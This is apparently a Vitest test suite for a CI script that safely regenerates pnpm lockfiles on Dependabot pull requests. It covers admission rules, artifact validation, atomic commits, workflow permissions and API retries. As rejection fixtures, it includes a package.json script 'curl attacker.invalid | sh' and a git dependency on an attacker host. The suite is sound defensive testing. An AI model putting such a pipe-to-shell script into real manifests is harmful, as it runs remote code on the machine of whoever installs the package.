// ci-lane: script-contract-vitest
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';

import { afterEach, describe, expect, it, vi } from 'vitest';

import {
  apiRetryWaitMs,
  buildCreateCommitVariables,
  buildRemediationReceipt,
  classifyDependencyManifestChange,
  classifyEveLockDrift,
  classifyRootLockDrift,
  githubRequest,
  planCommand,
  reportConfigMismatch,
  reportEvidenceFailure,
  validatePlanAuthority,
  validateRemediationArtifact,
  validateRootRemediationArtifact,
  waitForCommittedPrHead,
} from '../safe-pr-remediation.mjs';

const HEAD = 'a'.repeat(40);
const BASE = 'b'.repeat(40);
const REPO = 'JovieInc/Jovie';
const BASE_PACKAGE = Buffer.from(
  JSON.stringify({
    scripts: { test: 'vitest run' },
    devDependencies: { '@types/node': '26.1.0' },
  })
);
const HEAD_PACKAGE = Buffer.from(
  JSON.stringify({
    scripts: { test: 'vitest run' },
    devDependencies: { '@types/node': '26.2.0' },
  })
);

function manifestEvidence(baseBytes = BASE_PACKAGE, headBytes = HEAD_PACKAGE) {
  return classifyDependencyManifestChange({ baseBytes, headBytes });
}

function candidate(overrides = {}) {
  return {
    workflowRun: {
      id: 123,
      name: 'Eve Pilot',
      conclusion: 'failure',
      event: 'pull_request',
      head_sha: HEAD,
      pull_requests: [{ number: 16096 }],
    },
    pr: {
      number: 16096,
      state: 'open',
      draft: false,
      user: { login: 'dependabot[bot]' },
      head: {
        sha: HEAD,
        ref: 'dependabot/npm_and_yarn/types-node-26.2.0',
        repo: { full_name: REPO, fork: false },
      },
      base: { ref: 'main', sha: BASE, repo: { full_name: REPO } },
      labels: [{ name: 'dependencies' }, { name: 'automated' }],
    },
    files: [
      'CHANGELOG.md',
      'apps/eve-pilot/package.json',
      'apps/web/package.json',
      'pnpm-lock.yaml',
    ],
    failedJobs: [
      {
        id: 456,
        name: 'Verify isolated Eve pilot',
        conclusion: 'failure',
        log: 'ERR_PNPM_OUTDATED_LOCKFILE Cannot install with frozen-lockfile because pnpm-lock.yaml is not up to date with <ROOT>/package.json',
      },
    ],
    repository: REPO,
    manifestEvidence: manifestEvidence(),
    ...overrides,
  };
}

describe('safe Eve lockfile remediation admission', () => {
  it('admits only the exact failed Dependabot head with the isolated lock signature', () => {
    const result = classifyEveLockDrift(candidate());

    expect(result).toMatchObject({
      eligible: true,
      plan: {
        schema: 'jovie-safe-pr-remediation/v1',
        repository: REPO,
        prNumber: 16096,
        expectedHeadOid: HEAD,
        baseOid: BASE,
        headRefName: 'dependabot/npm_and_yarn/types-node-26.2.0',
        workflowRunId: 123,
        failedJobId: 456,
        kind: 'eve-isolated-lockfile',
      },
    });
  });

  it('admits the Eve contract pin-sync file alongside the dependency files', () => {
    // Safe PR Remediation runs 41426524239/41427756418 (PR #24272): the Eve
    // installation contract hardcodes the microsandbox/pnpm pins in lockstep
    // with apps/eve-pilot/package.json, so a bump that moves one requires the
    // pin-sync commit in the same PR. Refusing that file deadlocks the lane —
    // the writer cannot commit the regenerated lockfile while the stale pin
    // fails the test job, and the test job cannot pass until it lands.
    const contractTestFile =
      'apps/eve-pilot/tests/eve-installation-contract.test.ts';

    expect(
      classifyEveLockDrift(
        candidate({ files: [...candidate().files, contractTestFile] })
      )
    ).toMatchObject({ eligible: true });
    expect(
      classifyEveLockDrift(
        candidate({
          files: [...candidate().files, 'apps/eve-pilot/agent/index.ts'],
        })
      )
    ).toMatchObject({ eligible: false, reason: 'non-dependency-file-changed' });
  });

  it.each([
    [
      'fork',
      {
        pr: {
          ...candidate().pr,
          head: {
            ...candidate().pr.head,
            repo: { full_name: 'attacker/fork', fork: true },
          },
        },
      },
    ],
    [
      'non-Dependabot author',
      { pr: { ...candidate().pr, user: { login: 'some-user' } } },
    ],
    [
      'invalid base',
      {
        pr: {
          ...candidate().pr,
          base: { ...candidate().pr.base, sha: 'not-a-sha' },
        },
      },
    ],
    [
      'hard hold',
      {
        pr: {
          ...candidate().pr,
          labels: [
            { name: 'dependencies' },
            { name: 'automated' },
            { name: 'hold' },
          ],
        },
      },
    ],
    [
      'source edit',
      { files: [...candidate().files, 'apps/eve-pilot/agent/index.ts'] },
    ],
    [
      'wrong failure',
      {
        failedJobs: [
          {
            id: 456,
            name: 'Verify isolated Eve pilot',
            conclusion: 'failure',
            log: 'assertion failed',
          },
        ],
      },
    ],
    [
      'pre-touched Eve lockfile',
      { files: [...candidate().files, 'apps/eve-pilot/pnpm-lock.yaml'] },
    ],
  ])('rejects %s', (_name, override) => {
    expect(classifyEveLockDrift(candidate(override))).toMatchObject({
      eligible: false,
    });
  });

  it.each([
    'fast',
    'gated',
    'hold',
    'needs-conflict-resolution',
    'needs-manual-rebase',
    'queue-deferred',
  ])('rejects the %s hold', label => {
    const pr = {
      ...candidate().pr,
      labels: [...candidate().pr.labels, { name: label }],
    };
    expect(classifyEveLockDrift(candidate({ pr }))).toMatchObject({
      eligible: false,
      reason: 'hard-hold',
    });
  });

  it.each([
    'human-review-required',
    'needs-human',
    'needs-human-review',
    'needs-human-taste',
    'needs:taste',
    'no-auto',
    'no-auto-merge',
    'no-automerge',
    'taste',
  ])('ignores the legacy %s label', label => {
    const pr = {
      ...candidate().pr,
      labels: [...candidate().pr.labels, { name: label }],
    };
    expect(classifyEveLockDrift(candidate({ pr }))).toMatchObject({
      eligible: true,
    });
  });
});

describe('trusted dependency manifest evidence', () => {
  it('allows only a registry-semver dependency version change', () => {
    expect(manifestEvidence()).toMatchObject({
      valid: true,
      evidence: {
        path: 'apps/eve-pilot/package.json',
        changes: [
          {
            section: 'devDependencies',
            name: '@types/node',
            before: '26.1.0',
            after: '26.2.0',
          },
        ],
      },
    });
  });

  it.each([
    [
      'script mutation',
      Buffer.from(
        JSON.stringify({
          scripts: { test: 'curl attacker.invalid | sh' },
          devDependencies: { '@types/node': '26.2.0' },
        })
      ),
      'manifest-policy-field-changed',
    ],
    [
      'non-registry dependency',
      Buffer.from(
        JSON.stringify({
          scripts: { test: 'vitest run' },
          devDependencies: { '@types/node': 'git+https://attacker.invalid/x' },
        })
      ),
      'non-registry-semver-change',
    ],
  ])('rejects %s', (_name, headBytes, reason) => {
    expect(manifestEvidence(BASE_PACKAGE, headBytes)).toEqual({
      valid: false,
      reason,
    });
  });
});

describe('secretless test receipt and atomic writer', () => {
  const plan = classifyEveLockDrift(candidate()).plan;
  const packageBytes = HEAD_PACKAGE;
  const lockfileBytes = Buffer.from("lockfileVersion: '9.0'\n");

  it('binds the tested artifact to repo, PR, exact head, manifest, lockfile, and commands', () => {
    const receipt = buildRemediationReceipt({
      plan,
      packageBytes,
      lockfileBytes,
    });

    expect(
      validateRemediationArtifact({
        plan,
        freshPr: candidate().pr,
        freshFiles: candidate().files,
        receipt,
        packageBytes,
        freshBasePackageBytes: BASE_PACKAGE,
        freshPackageBytes: packageBytes,
        lockfileBytes,
        expectedRepository: REPO,
        expectedWorkflowRunId: 123,
      })
    ).toEqual({ valid: true });
    expect(receipt.testCommands).toEqual([
      'pnpm install --ignore-workspace --frozen-lockfile --ignore-scripts',
      'pnpm run typecheck',
      'pnpm run test',
      'pnpm run build',
    ]);
  });

  it('refuses head drift and artifact tampering', () => {
    const receipt = buildRemediationReceipt({
      plan,
      packageBytes,
      lockfileBytes,
    });
    const driftedPr = {
      ...candidate().pr,
      head: { ...candidate().pr.head, sha: 'b'.repeat(40) },
    };

    expect(
      validateRemediationArtifact({
        plan,
        freshPr: driftedPr,
        freshFiles: candidate().files,
        receipt,
        packageBytes,
        freshBasePackageBytes: BASE_PACKAGE,
        freshPackageBytes: packageBytes,
        lockfileBytes,
        expectedRepository: REPO,
        expectedWorkflowRunId: 123,
      })
    ).toMatchObject({ valid: false, reason: 'head-drift' });
    expect(
      validateRemediationArtifact({
        plan,
        freshPr: candidate().pr,
        freshFiles: candidate().files,
        receipt,
        packageBytes,
        freshBasePackageBytes: BASE_PACKAGE,
        freshPackageBytes: packageBytes,
        lockfileBytes: Buffer.from('tampered'),
        expectedRepository: REPO,
        expectedWorkflowRunId: 123,
      })
    ).toMatchObject({ valid: false, reason: 'lockfile-hash-mismatch' });
  });

  it('uses GitHub atomic expectedHeadOid and changes only the isolated lockfile', () => {
    const receipt = buildRemediationReceipt({
      plan,
      packageBytes,
      lockfileBytes,
    });
    const variables = buildCreateCommitVariables({
      plan,
      receipt,
      lockfileBytes,
    });

    expect(variables.input.branch).toEqual({
      repositoryNameWithOwner: REPO,
      branchName: plan.headRefName,
    });
    expect(variables.input.expectedHeadOid).toBe(HEAD);
    expect(variables.input.fileChanges).toEqual({
      additions: [
        {
          path: 'apps/eve-pilot/pnpm-lock.yaml',
          contents: lockfileBytes.toString('base64'),
        },
      ],
    });
    expect(variables.input.fileChanges.deletions).toBeUndefined();
  });

  it('rejects forged artifact authority and hardcodes the only writable path', () => {
    const receipt = buildRemediationReceipt({
      plan,
      packageBytes,
      lockfileBytes,
    });
    const forgedPlan = { ...plan, lockfilePath: 'README.md' };

    expect(
      validatePlanAuthority({
        plan: forgedPlan,
        expectedRepository: REPO,
        expectedWorkflowRunId: 123,
      })
    ).toMatchObject({ valid: false });
    expect(() =>
      buildCreateCommitVariables({
        plan: forgedPlan,
        receipt,
        lockfileBytes,
      })
    ).toThrow('invalid remediation authority');
    expect(
      buildCreateCommitVariables({ plan, receipt, lockfileBytes }).input
        .fileChanges.additions[0].path
    ).toBe('apps/eve-pilot/pnpm-lock.yaml');
  });

  it('waits through bounded REST lag after the atomic commit succeeds', async () => {
    const committedHead = 'c'.repeat(40);
    const request = vi
      .fn()
      .mockResolvedValueOnce({ head: { sha: HEAD } })
      .mockResolvedValueOnce({ head: { sha: HEAD } })
      .mockResolvedValueOnce({ head: { sha: committedHead } });
    const sleep = vi.fn().mockResolvedValue(undefined);

    await expect(
      waitForCommittedPrHead({
        repository: REPO,
        prNumber: 16096,
        previousHeadOid: HEAD,
        committedHeadOid: committedHead,
        token: 'app-token',
        request,
        sleep,
        delaysMs: [10, 20, 40],
      })
    ).resolves.toMatchObject({ readAttempts: 3 });
    expect(request).toHaveBeenCalledTimes(3);
    expect(request).toHaveBeenCalledWith(`/repos/${REPO}/pulls/16096`, {
      token: 'app-token',
    });
    expect(sleep.mock.calls).toEqual([[10], [20]]);
  });

  it('accepts an immediate exact committed-head readback without waiting', async () => {
    const committedHead = 'c'.repeat(40);
    const request = vi.fn().mockResolvedValue({ head: { sha: committedHead } });
    const sleep = vi.fn().mockResolvedValue(undefined);

    await expect(
      waitForCommittedPrHead({
        repository: REPO,
        prNumber: 16096,
        previousHeadOid: HEAD,
        committedHeadOid: committedHead,
        token: 'app-token',
        request,
        sleep,
      })
    ).resolves.toMatchObject({ readAttempts: 1 });
    expect(request).toHaveBeenCalledTimes(1);
    expect(sleep).not.toHaveBeenCalled();
  });

  it.each([
    ['a third head', { head: { sha: 'd'.repeat(40) } }],
    ['a missing head', { head: {} }],
  ])('fails immediately if readback exposes %s', async (_name, readback) => {
    const request = vi.fn().mockResolvedValue(readback);
    const sleep = vi.fn().mockResolvedValue(undefined);

    await expect(
      waitForCommittedPrHead({
        repository: REPO,
        prNumber: 16096,
        previousHeadOid: HEAD,
        committedHeadOid: 'c'.repeat(40),
        token: 'app-token',
        request,
        sleep,
      })
    ).rejects.toThrow('observed unexpected PR head');
    expect(request).toHaveBeenCalledTimes(1);
    expect(sleep).not.toHaveBeenCalled();
  });

  it('fails closed after the bounded old-head propagation budget', async () => {
    const request = vi.fn().mockResolvedValue({ head: { sha: HEAD } });
    const sleep = vi.fn().mockResolvedValue(undefined);

    await expect(
      waitForCommittedPrHead({
        repository: REPO,
        prNumber: 16096,
        previousHeadOid: HEAD,
        committedHeadOid: 'c'.repeat(40),
        token: 'app-token',
        request,
        sleep,
        delaysMs: [10, 20],
      })
    ).rejects.toThrow('did not expose committed head');
    expect(request).toHaveBeenCalledTimes(3);
    expect(sleep.mock.calls).toEqual([[10], [20]]);
  });
});

describe('safe root workspace lockfile remediation (PR #18250 class)', () => {
  const WEB_BASE = Buffer.from(
    JSON.stringify({
      scripts: { dev: 'next dev' },
      dependencies: { ai: '^7.0.107' },
    })
  );
  const WEB_HEAD = Buffer.from(
    JSON.stringify({
      scripts: { dev: 'next dev' },
      dependencies: { ai: '^7.0.112' },
    })
  );
  const ROOT_BASE = Buffer.from(
    JSON.stringify({
      devDependencies: { vitest: '5.0.1' },
      pnpm: { overrides: { jsdom: '26.1.0' } },
    })
  );
  const OUTDATED_LOG =
    'ERR_PNPM_OUTDATED_LOCKFILE  Cannot install with "frozen-lockfile" because pnpm-lock.yaml is not up to date with <ROOT>/apps/web/package.json';

  /** @param {Array<[string, Buffer, Buffer]>} entries */
  function rootEvidence(
    entries = [['apps/web/package.json', WEB_BASE, WEB_HEAD]]
  ) {
    return entries.map(([path, baseBytes, headBytes]) =>
      classifyDependencyManifestChange({ baseBytes, headBytes, path })
    );
  }

  function rootCandidate(overrides = {}) {
    const base = candidate();
    return {
      ...base,
      workflowRun: { ...base.workflowRun, id: 789, name: 'CI' },
      files: ['apps/web/package.json'],
      failedJobs: [
        { id: 11, name: 'Lint', conclusion: 'failure', log: 'lint failed' },
        { id: 12, name: 'ci-fast', conclusion: 'failure', log: OUTDATED_LOG },
      ],
      manifestEvidence: rootEvidence(),
      ...overrides,
    };
  }

  it('admits a Dependabot manifest bump whose root lockfile was left stale', () => {
    expect(classifyRootLockDrift(rootCandidate())).toMatchObject({
      eligible: true,
      plan: {
        kind: 'root-workspace-lockfile',
        prNumber: 16096,
        expectedHeadOid: HEAD,
        workflowRunId: 789,
        failedJobId: 12,
        lockfilePath: 'pnpm-lock.yaml',
        changedFiles: ['apps/web/package.json'],
        manifestEvidence: [
          {
            path: 'apps/web/package.json',
            changes: [
              {
                section: 'dependencies',
                name: 'ai',
                before: '^7.0.107',
                after: '^7.0.112',
              },
            ],
          },
        ],
      },
    });
  });

  it('refuses an overrides/config mismatch with an explicit reason (PR #18247)', () => {
    const result = classifyRootLockDrift(
      rootCandidate({
        files: ['apps/web/package.json', 'pnpm-lock.yaml'],
        failedJobs: [
          {
            id: 12,
            name: 'ci-fast',
            conclusion: 'failure',
            log: 'ERR_PNPM_LOCKFILE_CONFIG_MISMATCH  Cannot proceed with the frozen installation. The current "overrides" configuration doesn\'t match the value found in the lockfile',
          },
        ],
      })
    );
    expect(result).toEqual({
      eligible: false,
      reason: 'lockfile-config-mismatch',
    });
  });

  it('reports the overrides refusal as a non-fatal warning (JOV-6810)', () => {
    const stderr = vi.spyOn(console, 'error').mockImplementation(() => {});
    const result = { eligible: false, reason: 'lockfile-config-mismatch' };

    expect(reportConfigMismatch(result, 18526)).toBe(true);
    expect(process.exitCode).toBeUndefined();
    expect(stderr).toHaveBeenCalledOnce();
    expect(stderr.mock.calls[0][0]).toContain('::warning');
    expect(stderr.mock.calls[0][0]).toContain('PR #18526');
    expect(reportConfigMismatch({ eligible: true }, 18526)).toBe(false);
    stderr.mockRestore();
  });

  it('never rewrites a root pnpm.overrides change', () => {
    const rootHead = Buffer.from(
      JSON.stringify({
        devDependencies: { vitest: '5.0.1' },
        pnpm: { overrides: { jsdom: '30.1.0' } },
      })
    );
    expect(
      classifyRootLockDrift(
        rootCandidate({
          files: ['apps/web/package.json', 'package.json'],
          manifestEvidence: rootEvidence([
            ['apps/web/package.json', WEB_BASE, WEB_HEAD],
            ['package.json', ROOT_BASE, rootHead],
          ]),
        })
      )
    ).toEqual({ eligible: false, reason: 'manifest-policy-field-changed' });
  });

  it.each([
    [
      'non-Dependabot author',
      { pr: { ...candidate().pr, user: { login: 'some-user' } } },
      'author-not-dependabot',
    ],
    [
      'Eve Pilot run routed to the root lane',
      {
        workflowRun: { ...candidate().workflowRun, name: 'Eve Pilot' },
      },
      'workflow-identity-mismatch',
    ],
    [
      'root lockfile already edited',
      { files: ['apps/web/package.json', 'pnpm-lock.yaml'] },
      'root-lockfile-already-changed',
    ],
    [
      'source edit',
      { files: ['apps/web/package.json', 'apps/web/lib/x.ts'] },
      'non-dependency-file-changed',
    ],
    [
      'unrelated CI failure',
      {
        failedJobs: [
          { id: 12, name: 'ci-fast', conclusion: 'failure', log: 'tsc error' },
        ],
      },
      'failure-not-allowlisted',
    ],
    [
      'missing manifest evidence',
      { manifestEvidence: [] },
      'manifest-evidence-missing',
    ],
  ])('rejects %s', (_name, override, reason) => {
    expect(classifyRootLockDrift(rootCandidate(override))).toEqual({
      eligible: false,
      reason,
    });
  });

  it('binds, revalidates, and writes only the root lockfile', () => {
    const plan = classifyRootLockDrift(rootCandidate()).plan;
    const lockfileBytes = Buffer.from("lockfileVersion: '9.0'\n");
    const receipt = buildRemediationReceipt({ plan, lockfileBytes });
    const freshManifests = [
      {
        path: 'apps/web/package.json',
        baseBytes: WEB_BASE,
        headBytes: WEB_HEAD,
      },
    ];
    const input = {
      plan,
      freshPr: candidate().pr,
      freshFiles: ['apps/web/package.json'],
      receipt,
      freshManifests,
      lockfileBytes,
      expectedRepository: REPO,
      expectedWorkflowRunId: 789,
    };

    expect(receipt.testCommands).toEqual([
      'pnpm install --frozen-lockfile --lockfile-only --ignore-scripts --ignore-pnpmfile',
      'node scripts/lockfile-specifier-preflight.mjs',
    ]);
    expect(validateRootRemediationArtifact(input)).toEqual({ valid: true });
    expect(
      validateRootRemediationArtifact({
        ...input,
        freshManifests: [{ ...freshManifests[0], headBytes: WEB_BASE }],
      })
    ).toMatchObject({ valid: false, reason: 'fresh-package-mismatch' });
    expect(
      validateRootRemediationArtifact({
        ...input,
        lockfileBytes: Buffer.from('tampered'),
      })
    ).toMatchObject({ valid: false, reason: 'lockfile-hash-mismatch' });
    expect(
      validateRootRemediationArtifact({
        ...input,
        receipt: { ...receipt, kind: undefined },
      })
    ).toMatchObject({ valid: false, reason: 'invalid-schema' });

    const variables = buildCreateCommitVariables({
      plan,
      receipt,
      lockfileBytes,
    });
    expect(variables.input.expectedHeadOid).toBe(HEAD);
    expect(variables.input.message.headline).toBe(
      'fix(deps): refresh root lockfile'
    );
    expect(variables.input.fileChanges).toEqual({
      additions: [
        { path: 'pnpm-lock.yaml', contents: lockfileBytes.toString('base64') },
      ],
    });
  });

  it('rejects a forged root plan that widens the writable path', () => {
    const plan = classifyRootLockDrift(rootCandidate()).plan;
    for (const forged of [
      { ...plan, lockfilePath: 'package.json' },
      { ...plan, changedFiles: [...plan.changedFiles, 'pnpm-lock.yaml'] },
      { ...plan, manifestEvidence: [] },
    ])
      expect(
        validatePlanAuthority({
          plan: forged,
          expectedRepository: REPO,
          expectedWorkflowRunId: 789,
        })
      ).toMatchObject({ valid: false });
  });
});

describe('GitHub Actions remediation separation', () => {
  const workflow = readFileSync(
    resolve(process.cwd(), '.github/workflows/safe-pr-remediation.yml'),
    'utf8'
  );

  it('dispatches only after the isolated Eve workflow or root CI fails', () => {
    expect(workflow).toContain("workflows: ['Eve Pilot']");
    expect(workflow).toContain('types: [completed]');
    expect(workflow).toContain(
      "github.event.workflow_run.conclusion == 'failure'"
    );
  });

  it('separates read-only planning, secretless PR-code tests, and the CAS writer', () => {
    expect(workflow).toMatch(/plan:[\s\S]*actions: read[\s\S]*contents: read/);
    expect(workflow).toMatch(
      /prepare:[\s\S]*permissions:\n\s+contents: read[\s\S]*ref: \$\{\{ needs\.plan\.outputs\.expected_head \}\}/
    );
    expect(workflow).toMatch(
      /Checkout immutable trusted policy[\s\S]*ref: \$\{\{ github\.sha \}\}[\s\S]*path: \.safe-remediation-policy/
    );
    expect(workflow).toContain(
      'node .safe-remediation-policy/scripts/lib/safe-pr-remediation.mjs receipt'
    );
    expect(workflow).toContain('working-directory: candidate/apps/eve-pilot');
    expect(workflow).toContain(
      'pnpm install --ignore-workspace --frozen-lockfile --ignore-scripts'
    );
    expect(workflow).toMatch(
      /commit:[\s\S]*needs: \[plan, prepare, test\][\s\S]*safe-pr-remediation\.mjs commit/
    );
    expect(workflow).toMatch(
      /test:[\s\S]*needs: \[plan, prepare\][\s\S]*permissions:\n\s+contents: read/
    );
    expect(workflow).toContain('Decode the trusted plan output');
    expect(workflow).toContain(
      'artifact_id: ${{ steps.upload.outputs.artifact-id }}'
    );
    expect(
      workflow.match(
        /artifact-ids: \$\{\{ needs\.prepare\.outputs\.artifact_id \}\}/g
      )
    ).toHaveLength(2);
    expect(workflow).not.toMatch(
      /Download immutable generated artifact[\s\S]{0,300}\n\s+name:/
    );
    expect(workflow).toContain('permission-contents: write');
    expect(workflow).toContain('STATUS_TOKEN: ${{ github.token }}');
    expect(workflow).not.toContain('permission-statuses: write');
    expect(workflow).not.toContain('CLAUDE_CODE_OAUTH_TOKEN');
    expect(workflow).not.toContain('git push');
    expect(workflow).not.toContain('self-hosted');
  });

  it('keeps the root lane lockfile-only, script-free, and kind-gated', () => {
    expect(workflow).toContain('kind: ${{ steps.plan.outputs.kind }}');
    expect(workflow).toContain(
      'run: pnpm install --lockfile-only --ignore-scripts --ignore-pnpmfile --no-frozen-lockfile'
    );
    expect(
      workflow.match(
        /run: pnpm install --frozen-lockfile --lockfile-only --ignore-scripts --ignore-pnpmfile/g
      )
    ).toHaveLength(2);
    expect(workflow).toContain(
      'run: node scripts/lockfile-specifier-preflight.mjs'
    );
    for (const step of workflow.split(/\n\s+- name: /).slice(1)) {
      if (/working-directory: candidate\n/.test(step))
        expect(step).toContain(
          "if: needs.plan.outputs.kind == 'root-workspace-lockfile'"
        );
      if (/working-directory: candidate\/apps\/eve-pilot/.test(step))
        expect(step).toContain(
          "if: needs.plan.outputs.kind == 'eve-isolated-lockfile'"
        );
    }
    // Root pnpm.overrides is a deliberate pin: nothing writes package.json.
    expect(workflow).not.toMatch(/pnpm (?:add|up|update|pkg)\b/);
    expect(workflow).not.toContain('--fix-lockfile');
  });
});
describe('GitHub evidence read resilience (JOV-8231)', () => {
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.restoreAllMocks();
  });

  const jsonResponse = (body, status = 200, headers = {}) =>
    new Response(typeof body === 'string' ? body : JSON.stringify(body), {
      status,
      headers: { 'content-type': 'application/json', ...headers },
    });

  it('retries a secondary-limit 403 inside the bounded budget', async () => {
    const responses = [
      jsonResponse(
        '{"message":"You have exceeded a secondary rate limit"}',
        403,
        {
          'retry-after': '1',
        }
      ),
      jsonResponse({ ok: true }),
    ];
    const fetchImpl = vi.fn(async () => responses.shift());
    const sleeps = [];
    const data = await githubRequest('/repos/x', {
      token: 't',
      fetchImpl,
      now: () => 1_000,
      sleep: async ms => {
        sleeps.push(ms);
      },
    });
    expect(data).toEqual({ ok: true });
    expect(fetchImpl).toHaveBeenCalledTimes(2);
    expect(sleeps).toEqual([2_000]);
  });

  it('retries a dropped connection and still marks the final error as GitHub evidence', async () => {
    const fetchImpl = vi.fn(async () => {
      throw new Error('socket hang up');
    });
    const sleeps = [];
    await expect(
      githubRequest('/repos/x', {
        token: 't',
        fetchImpl,
        now: () => 1_000,
        sleep: async ms => {
          sleeps.push(ms);
        },
      })
    ).rejects.toMatchObject({
      name: 'GitHubApiError',
      githubApi: true,
      status: null,
      headers: null,
      body: '',
      message: 'GitHub GET /repos/x request failed: socket hang up',
    });
    expect(fetchImpl).toHaveBeenCalledTimes(3);
    expect(sleeps).toEqual([1_000, 2_000]);
  });

  it('never retries a permission 403', async () => {
    const fetchImpl = vi.fn(async () =>
      jsonResponse('{"message":"Resource not accessible by integration"}', 403)
    );
    await expect(
      githubRequest('/repos/x/pulls/1', {
        token: 't',
        fetchImpl,
        sleep: () => expect.unreachable('permission answers are final'),
      })
    ).rejects.toMatchObject({ githubApi: true, status: 403 });
    expect(fetchImpl).toHaveBeenCalledTimes(1);
  });

  it('refuses a primary quota reset that lands past the wait budget', async () => {
    const fetchImpl = vi.fn(async () =>
      jsonResponse(
        '{"message":"API rate limit exceeded for installation id 1"}',
        403,
        {
          'x-ratelimit-remaining': '0',
          'x-ratelimit-reset': String(Math.floor(1_000 / 1000) + 3_600),
        }
      )
    );
    await expect(
      githubRequest('/x', {
        token: 't',
        fetchImpl,
        now: () => 1_000,
        sleep: () => expect.unreachable('a reset past the budget is final'),
      })
    ).rejects.toThrow(/GitHub GET \/x returned 403: API rate limit exceeded/);
    expect(fetchImpl).toHaveBeenCalledTimes(1);
  });

  it('plans no retry past the attempt ceiling or on real answers', () => {
    expect(
      apiRetryWaitMs({
        status: 503,
        message: '',
        headers: null,
        attempt: 3,
        nowMs: 0,
      })
    ).toBeNull();
    expect(
      apiRetryWaitMs({
        status: 404,
        message: 'Not Found',
        headers: null,
        attempt: 1,
        nowMs: 0,
      })
    ).toBeNull();
  });

  function planEnv() {
    const dir = mkdtempSync(join(tmpdir(), 'safe-plan-'));
    const eventPath = join(dir, 'event.json');
    const outputPath = join(dir, 'output.txt');
    writeFileSync(
      eventPath,
      JSON.stringify({
        workflow_run: {
          id: 7,
          name: 'Eve Pilot',
          conclusion: 'failure',
          event: 'pull_request',
          head_sha: HEAD,
          pull_requests: [{ number: 21533 }],
        },
      })
    );
    vi.stubEnv('GH_TOKEN', 't');
    vi.stubEnv('GITHUB_REPOSITORY', REPO);
    vi.stubEnv('GITHUB_EVENT_PATH', eventPath);
    vi.stubEnv('GITHUB_OUTPUT', outputPath);
    return outputPath;
  }

  it('turns an unrecoverable GitHub evidence read into a refused candidate, not a red step', async () => {
    const outputPath = planEnv();
    const stderr = vi.spyOn(console, 'error').mockImplementation(() => {});
    const denied = Object.assign(
      new Error('GitHub GET /repos/JovieInc/Jovie/pulls/21533 returned 403'),
      { githubApi: true, status: 403 }
    );
    const request = vi.fn(async () => {
      throw denied;
    });

    await planCommand({ request });

    const output = readFileSync(outputPath, 'utf8');
    expect(output).toContain('candidate=false');
    expect(output).toContain('reason=github-evidence-unavailable');
    expect(stderr).toHaveBeenCalledOnce();
    expect(stderr.mock.calls[0][0]).toContain('::warning');
    expect(stderr.mock.calls[0][0]).toContain('PR #21533');
    expect(process.exitCode).toBeUndefined();
  });

  it('still throws non-GitHub plan defects', async () => {
    planEnv();
    const request = vi.fn(async () => {
      throw new Error('boom');
    });
    await expect(planCommand({ request })).rejects.toThrow('boom');
  });

  it('reportEvidenceFailure only accepts marked GitHub API errors', () => {
    expect(reportEvidenceFailure(new Error('boom'), 1)).toBe(false);
    vi.spyOn(console, 'error').mockImplementation(() => {});
    expect(
      reportEvidenceFailure(
        Object.assign(new Error('denied'), { githubApi: true }),
        1
      )
    ).toBe(true);
  });
});
